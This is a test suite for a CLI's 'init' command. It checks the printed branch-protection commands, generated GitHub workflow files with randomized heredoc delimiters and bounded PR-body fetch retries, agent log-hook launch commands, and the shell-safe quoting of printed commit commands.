    const text = note('branches/main/protection')
    expect(text).toContain('--input -')
    expect(text).not.toMatch(/ -[Ff] /)
    expect(bodyOf(text)).toEqual({
      required_status_checks: {
        strict: false,
        contexts: [jobName(CHECKS_WORKFLOW_PATH, 'vinaya-checks'), jobName(REVIEW_WORKFLOW_PATH, 'vinaya-review')]
      },
      required_pull_request_reviews: { required_approving_review_count: 1 },
      enforce_admins: true,
      restrictions: null
    })
  })

  it('the command reaches gh whole, both from the install diff and as printed after installing', async () => {
    // A stand-in `gh` that writes its standard input back out: what a paste of the printed text would send.
    const bin = join(root, 'stub-bin')
    mkdirSync(bin)
    writeFileSync(join(bin, 'gh'), '#!/bin/sh\ncat\n', { mode: 0o755 })
    const out = await captureStdout(() => runInit(['--yes'], makeDeps()))
    const pastes = [...out.matchAll(/^ *gh api -X PUT [\s\S]*?\}'$/gm)].map((m) => m[0])
    expect(pastes.length).toBe(2)
    for (const paste of pastes) {
      const sent = execFileSync('bash', ['-c', paste], {
        env: { ...process.env, PATH: `${bin}:${process.env.PATH}` },
        encoding: 'utf-8'
      })
      expect(JSON.parse(sent)).toEqual(bodyOf(note('branches/main/protection')))
    }
  })

  it('tells a public repository how to let the review gate start: command, settings page, why, undo', async () => {
    const out = await captureStdout(() => runInit(['--yes'], makeDeps()))

    for (const text of [note('branches/main/protection'), out]) {
      const flat = text.replace(/\s+/g, ' ')
      for (const phrase of [
        'GitHub blocks the event pull_request_target on a public repository',
        'the required review gate never starts, and no pull request can merge',
        'gh api -X POST repos/{owner}/{repo}/actions/policies --input -',
        'Settings, Actions, Policies',
        'checks out the default branch only, never runs code of the pull request and holds no write permission',
        'To undo it, delete the "Vinaya review gate" policy'
      ]) {
        expect(flat).toContain(phrase)
      }
    }
  })

  it('the text beside the command says when to require no approval, and why', () => {
    const text = note('branches/main/protection').replace(/\s+/g, ' ')
    for (const phrase of [
      'Set required_approving_review_count to 0 when factoryMode is on, or when one account opens and merges',
      "refuses an account's approval of its own pull request",
      "Vinaya's reviews are comments",
      'check still holds the merge',
      WAIVER_LABEL_REVIEW
    ]) {
      expect(text).toContain(phrase)
    }
  })

  it('the code owners advice names the key to add to the JSON and when to leave it out', () => {
    const text = note('CODEOWNERS').replace(/\s+/g, ' ')
    for (const phrase of [
      'add this key to the JSON',
      'inside "required_pull_request_reviews"',
      '"require_code_owner_reviews": true',
      'Leave it out in the two cases that set the number of approvals to 0 (factoryMode on, or one account'
    ]) {
      expect(text).toContain(phrase)
    }
  })

  it("this repository's checks and review workflows render to the committed files", () => {
    const repoRoot = join(import.meta.dir, '../../..')
    // Read as plain JSON: importing the config loader would add this suite to every config change's test selection.
    const config = JSON.parse(readFileSync(join(repoRoot, CONFIG_PATH), 'utf-8')) as { ci?: { setup?: string } }
    const ops = buildInitOps({
      owner: 'atta-labs',
      repo: 'vinaya',
      hookDir: '.husky',
      selfHost: detectVendoredVinaya(repoRoot),
      ciSetup: config.ci?.setup ?? null,
      agents: new Set<AgentVendor>()
    })
    for (const path of [CHECKS_WORKFLOW_PATH, REVIEW_WORKFLOW_PATH, REVIEW_VERDICT_WORKFLOW_PATH]) {
      const op = ops.find((o) => o.kind === 'create-file' && o.path === path)
      expect(op?.kind === 'create-file' ? op.content : '').toBe(readFileSync(join(repoRoot, path), 'utf-8'))
    }
  })

  it('no vendor selected: no PATH note is printed at all', () => {
    const prints = printMessages([])
    expect(prints.find((p) => p.message.includes('resolvable on PATH'))).toBeUndefined()
  })

  it('claude-only: names the claude command file, says nothing about gemini', () => {
    const prints = printMessages(['claude'])
    const pathNote = prints.find((p) => p.message.includes('resolvable on PATH'))
    expect(pathNote?.message).toContain('/vinaya <role>')
    expect(pathNote?.message).toContain('.claude/commands/vinaya.md')
    expect(pathNote?.message).not.toContain('.gemini')
  })

  it('gemini-only: names the gemini command file, never claims a `/vinaya <role>` command it never installed', () => {
    const prints = printMessages(['gemini'])
    const pathNote = prints.find((p) => p.message.includes('resolvable on PATH'))
    expect(pathNote?.message).toContain('.gemini/commands/vinaya.toml')
    expect(pathNote?.message).not.toContain('/vinaya <role>')
    expect(pathNote?.message).not.toContain('.claude')
  })

  it('skills-only: names the skill files, mentions neither claude nor gemini command files', () => {
    const prints = printMessages(['skills'])
    const pathNote = prints.find((p) => p.message.includes('resolvable on PATH'))
    expect(pathNote?.message).toContain('.agents/skills/vinaya-*/SKILL.md')
    expect(pathNote?.message).not.toContain('.claude/commands/vinaya.md')
    expect(pathNote?.message).not.toContain('.gemini/commands/vinaya.toml')
  })

  it('all three vendors: the rendered diff nests each note under its own heading, not a shared one', () => {
    // Exercise the real renderer (planInstall + renderInstallDiff), not just
    // the op's `group` string in isolation — this is what a real
    // `vinaya init --dry-run` run actually prints.
    const plan = planInstall(opsFor(['claude', 'gemini', 'skills']), root)
    const rendered = renderInstallDiff(plan)
    const pathHeaderIdx = rendered.indexOf('── Agent-native commands (printed, never applied) ──')
    const reviewTrustHeaderIdx = rendered.indexOf('── Review trust (printed, never applied) ──')
    const branchHeaderIdx = rendered.indexOf('── Branch protection (printed, never applied) ──')
    expect(pathHeaderIdx).toBeGreaterThan(-1)
    expect(reviewTrustHeaderIdx).toBeGreaterThan(-1)
    expect(branchHeaderIdx).toBeGreaterThan(-1)
    // Each heading is followed by its own note before the next heading starts.
    const pathSection = rendered.slice(pathHeaderIdx, reviewTrustHeaderIdx)
    expect(pathSection).toContain('resolvable on PATH')
    expect(pathSection).not.toContain('principals')
  })
})

// O5 (found live 2026-09-04): the PR-body heredoc delimiter in the generated
// "Fetch PR body" step must be unguessable by construction, not merely
// unlikely to collide — a nanosecond timestamp is neither.
describe('generated workflows — PR-body heredoc delimiter is real randomness (O5)', () => {
  it('vinaya-checks.yml and vinaya-body-checks.yml derive DELIM from openssl rand, never a timestamp', () => {
    const ops = buildInitOps({
      owner: 'acme',
      repo: 'widget',
      hookDir: '.husky',
      selfHost: null,
      ciSetup: null,
      agents: new Set<AgentVendor>()
    })
    const checks = ops.find((op) => op.kind === 'create-file' && op.path === CHECKS_WORKFLOW_PATH)
    const bodyChecks = ops.find((op) => op.kind === 'create-file' && op.path === BODY_CHECKS_WORKFLOW_PATH)
    expect(checks?.kind).toBe('create-file')
    expect(bodyChecks?.kind).toBe('create-file')
    for (const op of [checks, bodyChecks]) {
      if (op?.kind !== 'create-file') continue
      expect(op.content).toContain('DELIM="PR_BODY_$(openssl rand -hex 16)"')
      expect(op.content).not.toContain('date +%s%N')
    }
  })
})

// task 17, O3 — the "Fetch PR body" step re-reads until the body is
// internally consistent with what this run already knows, instead of
// trusting a single `gh pr view` that can race a `pr report --push`/`pr
// edit` still landing on the forge (measured live: #485/#520/#523 went red
// on closes-n, then green on the very next run with no code change).
describe('generated workflows — verified PR-body fetch, bounded backoff (O3)', () => {
  it('both vinaya-checks.yml and vinaya-body-checks.yml wait for a real CLOSES region, and fail loudly on exhaustion', () => {
    const ops = buildInitOps({
      owner: 'acme',
      repo: 'widget',
      hookDir: '.husky',
      selfHost: null,
      ciSetup: null,
      agents: new Set<AgentVendor>()
    })
    const checks = ops.find((op) => op.kind === 'create-file' && op.path === CHECKS_WORKFLOW_PATH)
    const bodyChecks = ops.find((op) => op.kind === 'create-file' && op.path === BODY_CHECKS_WORKFLOW_PATH)
    for (const op of [checks, bodyChecks]) {
      if (op?.kind !== 'create-file') continue
      // Retries, bounded — never an infinite wait.
      expect(op.content).toContain('MAX_ATTEMPTS=6')
      expect(op.content).toContain('sleep "$SLEEP_SECONDS"')
      // Waits only for a TASK branch's CLOSES region, never a non-task one.
      expect(op.content).toContain('^task/[^/]+/[^/]+$')
      expect(op.content).toContain(':CLOSES:START')
      // Fails loudly, naming what it waited for, on exhaustion — never a
      // silent pass-through to the check suite with a body it knows may be stale.
      expect(op.content).toContain('::error::Gave up after')
    }
  })

  it("no longer waits for the VINAYA:EVIDENCE block's Head to catch up (O1, task-run-v1 20) — both workflows now trigger only on events where the body already carries the fresh head, so evidence-fresh at the merge gate is the sole guard left", () => {
    const ops = buildInitOps({
      owner: 'acme',
      repo: 'widget',
      hookDir: '.husky',
      selfHost: null,
      ciSetup: null,
      agents: new Set<AgentVendor>()
    })
    const checks = ops.find((op) => op.kind === 'create-file' && op.path === CHECKS_WORKFLOW_PATH)
    const bodyChecks = ops.find((op) => op.kind === 'create-file' && op.path === BODY_CHECKS_WORKFLOW_PATH)
    for (const op of [checks, bodyChecks]) {
      if (op?.kind !== 'create-file') continue
      expect(op.content).not.toContain('EVIDENCE:START')
      expect(op.content).not.toContain('PR_HEAD_SHA')
      expect(op.content).not.toContain('catch up')
    }
  })

  it('vinaya-checks.yml and vinaya-body-checks.yml never trigger on synchronize; only vinaya-checks.yml adds ready_for_review (O1, task-run-v1 20)', () => {
    const ops = buildInitOps({
      owner: 'acme',
      repo: 'widget',
      hookDir: '.husky',
      selfHost: null,
      ciSetup: null,
      agents: new Set<AgentVendor>()
    })
    const checks = ops.find((op) => op.kind === 'create-file' && op.path === CHECKS_WORKFLOW_PATH)
    const bodyChecks = ops.find((op) => op.kind === 'create-file' && op.path === BODY_CHECKS_WORKFLOW_PATH)
    for (const [op, types] of [
      [checks, 'types: [opened, reopened, edited, ready_for_review]'],
      [bodyChecks, 'types: [opened, reopened, edited]']
    ] as const) {
      if (op?.kind !== 'create-file') throw new Error('expected a create-file op')
      expect(op.content).toContain(types)
      // No OTHER trigger type list survives in either workflow's own `on:`
      // block — this is the sole `types:` line each file declares, so a
      // future edit re-adding `synchronize` there cannot hide behind a
      // second, differently-worded trigger list.
      const typesLines = op.content.match(/^\s*types: \[.*\]$/gm) ?? []
      expect(typesLines).toEqual([`    ${types}`])
    }
  })

  it('both workflows generate the exact SAME fetch step — one rule, not two copies', () => {
    const ops = buildInitOps({
      owner: 'acme',
      repo: 'widget',
      hookDir: '.husky',
      selfHost: null,
      ciSetup: null,
      agents: new Set<AgentVendor>()
    })
    const checks = ops.find((op) => op.kind === 'create-file' && op.path === CHECKS_WORKFLOW_PATH)
    const bodyChecks = ops.find((op) => op.kind === 'create-file' && op.path === BODY_CHECKS_WORKFLOW_PATH)
    if (checks?.kind !== 'create-file' || bodyChecks?.kind !== 'create-file')
      throw new Error('expected create-file ops')
    const extractFetchStep = (content: string): string => {
      const start = content.indexOf('- name: Read the pull request over REST')
      const end = content.indexOf('\n      - name:', start + 1)
      return content.slice(start, end === -1 ? undefined : end)
    }
    expect(extractFetchStep(checks.content)).toBe(extractFetchStep(bodyChecks.content))
  })
})

describe('the Log hooks: launch shape (published pinned launch vs Log SDK source)', () => {
  it('an ordinary adopter runs the published vinaya-log program at the exact Log SDK version this command line depends on', async () => {
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    const cliPackage = JSON.parse(readFileSync(new URL('../package.json', import.meta.url), 'utf-8')) as {
      dependencies: Record<string, string>
    }
    expect(logSdkVersion()).toBe(cliPackage.dependencies['@attalabs/vinaya-log-sdk'] as string)
    const claude = readHooks(CLAUDE_SETTINGS_PATH)
    for (const event of CLAUDE_CODE_EVENTS) expect(commandsFor(claude, event)).toContain(PUBLISHED_CLAUDE_LOG_HOOK())
    const codex = readHooks(CODEX_HOOKS_PATH)
    for (const event of CODEX_EVENTS) expect(commandsFor(codex, event)).toEqual([PUBLISHED_CODEX_LOG_HOOK()])
  })

  function vendorTheCommandLine(): void {
    writeFileSync(
      join(root, 'package.json'),
      `${JSON.stringify({ name: 'vinaya', private: true, workspaces: ['apps/*', 'packages/*'] }, null, 2)}\n`
    )
    mkdirSync(join(root, 'apps/cli'), { recursive: true })
    writeFileSync(
      join(root, 'apps/cli/package.json'),
      `${JSON.stringify({ name: '@attalabs/vinaya', version: '0.4.6', bin: { vinaya: './dist/index.js' } }, null, 2)}\n`
    )
  }

  it('a repository that vendors the command line without the Log SDK source gets the published launch', async () => {
    vendorTheCommandLine()
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    const claude = readHooks(CLAUDE_SETTINGS_PATH)
    for (const event of CLAUDE_CODE_EVENTS) expect(commandsFor(claude, event)).toContain(PUBLISHED_CLAUDE_LOG_HOOK())
    const codex = readHooks(CODEX_HOOKS_PATH)
    for (const event of CODEX_EVENTS) expect(commandsFor(codex, event)).toEqual([PUBLISHED_CODEX_LOG_HOOK()])
  })

  it('a repository holding the source runs the Log SDK source with bun, never npx', async () => {
    vendorTheCommandLine()
    mkdirSync(join(root, dirname(LOG_SDK_SOURCE_BIN)), { recursive: true })
    writeFileSync(join(root, LOG_SDK_SOURCE_BIN), '')
    await captureStdout(() => runInit(['--yes'], makeDeps()))
    const claude = readHooks(CLAUDE_SETTINGS_PATH)
    for (const event of CLAUDE_CODE_EVENTS) {
      expect(commandsFor(claude, event)).toContain(`bun "$CLAUDE_PROJECT_DIR"/${LOG_SDK_SOURCE_BIN} hook claude-code`)
    }
    const codex = readHooks(CODEX_HOOKS_PATH)
    for (const event of CODEX_EVENTS) {
      expect(commandsFor(codex, event)).toEqual([`bun ${LOG_SDK_SOURCE_BIN} hook codex`])
    }
    expect(readFileSync(join(root, CLAUDE_SETTINGS_PATH), 'utf-8')).not.toContain('npx')
  })
})

describe('the printed commit command in a project with its own commit format', () => {
  const COMMIT_MSG_HOOK = join(import.meta.dir, '../../../harness/processes/vinaya-strict/gates/bin/commit-msg.ts')
  const SMALL_TYPES = { pattern: '^(chore|fix|feat): .+', template: 'chore: {summary}' }
  // Accepts every line Vinaya writes during a task run, and neither of the two install summaries.
  const LOOP_ONLY = { pattern: '^chore: (Regenerate|Put back|Settle) ', template: 'chore: {summary}' }

  const declare = (commits: { pattern: string; template: string }) =>
    writeFileSync(join(root, CONFIG_PATH), `${JSON.stringify({ commits }, null, 2)}\n`)
  const nextSteps = (out: string) => out.slice(out.indexOf('What you do next, in order:'))
  const commitCommand = (out: string) => (/^ *(git commit.*)$/m.exec(nextSteps(out))?.[1] ?? '') as string
  const env = () => ({ ...stripVinayaEnv(), HOME: root, GIT_CONFIG_GLOBAL: '/dev/null' })
  const run = (command: string, args: string[]) =>
    spawnSyncBudgeted(command, args, { cwd: root, env: env(), encoding: 'utf-8' })

  /** Runs the printed command in a real shell, then the real commit check on the message git recorded. */
  function commitAsPrinted(command: string): { subject: string; check: number | null } {
    run('git', ['init', '--quiet'])
    run('git', ['config', 'user.email', 'test@example.com'])
    run('git', ['config', 'user.name', 'Test'])
    run('git', ['add', 'README.md'])
    expect(run('/bin/sh', ['-c', command]).status).toBe(0)
    const subject = run('git', ['log', '-1', '--format=%s']).stdout.replace(/\n$/, '')
    const message = join(root, 'message')
    writeFileSync(message, `${subject}\n`)
    return { subject, check: run('bun', [COMMIT_MSG_HOOK, message]).status }
  }

  it.each([[['--yes']], [['--dry-run']]])('under %p the message passes the real commit check', async (args) => {
    declare(SMALL_TYPES)
    const out = await captureStdout(() => runInit(args, makeDeps()))
    expect(commitAsPrinted(commitCommand(out))).toEqual({ subject: 'chore: Install vinaya', check: 0 })
  })

  it('prints no message when none would be accepted, and names the format with its example', async () => {
    declare(LOOP_ONLY)
    const out = await captureStdout(() => runInit(['--dry-run'], makeDeps()))
    expect(commitCommand(out)).toBe('git commit')
    const steps = nextSteps(out)
    expect(steps).not.toContain('git commit -m')
    expect(steps).toContain('Write the first line of this commit yourself')
    expect(steps).toContain(`the pattern \`${LOOP_ONLY.pattern}\``)
    expect(steps).toContain('such as `chore: Regenerate controller-generated outputs`')
  })

  it('is recorded by git exactly when the template holds quotes, a dollar sign and a backtick', async () => {
    declare({ pattern: '^chore: .+', template: 'chore: it\'s "$HOME" `date` {summary}' })
    const out = await captureStdout(() => runInit(['--dry-run'], makeDeps()))
    expect(commitAsPrinted(commitCommand(out))).toEqual({
      subject: 'chore: it\'s "$HOME" `date` Install vinaya',
      check: 0
    })
  })

  it('names the format instead of `Type: Description` and gives the pull request a title', async () => {
    declare(SMALL_TYPES)
    const steps = nextSteps(await captureStdout(() => runInit(['--dry-run'], makeDeps())))
    expect(steps).toContain(`the pattern \`${SMALL_TYPES.pattern}\``)
    expect(steps).not.toContain('Type: Description')
    expect(steps).not.toContain('add it under `commits`')
    const title = /gh pr create --title "([^"]*)" --fill/.exec(steps)?.[1] ?? ''
    expect(checkForgeTitle(title).status).toBe('pass')
  })

  it('keeps the commit and pull request commands of a project without `commits`', async () => {
    const steps = nextSteps(await captureStdout(() => runInit(['--dry-run'], makeDeps())))
    expect(steps).toContain('git commit -m "Chore: Install vinaya"\n')
    expect(steps).toContain('gh pr create --fill\n')
  })
})
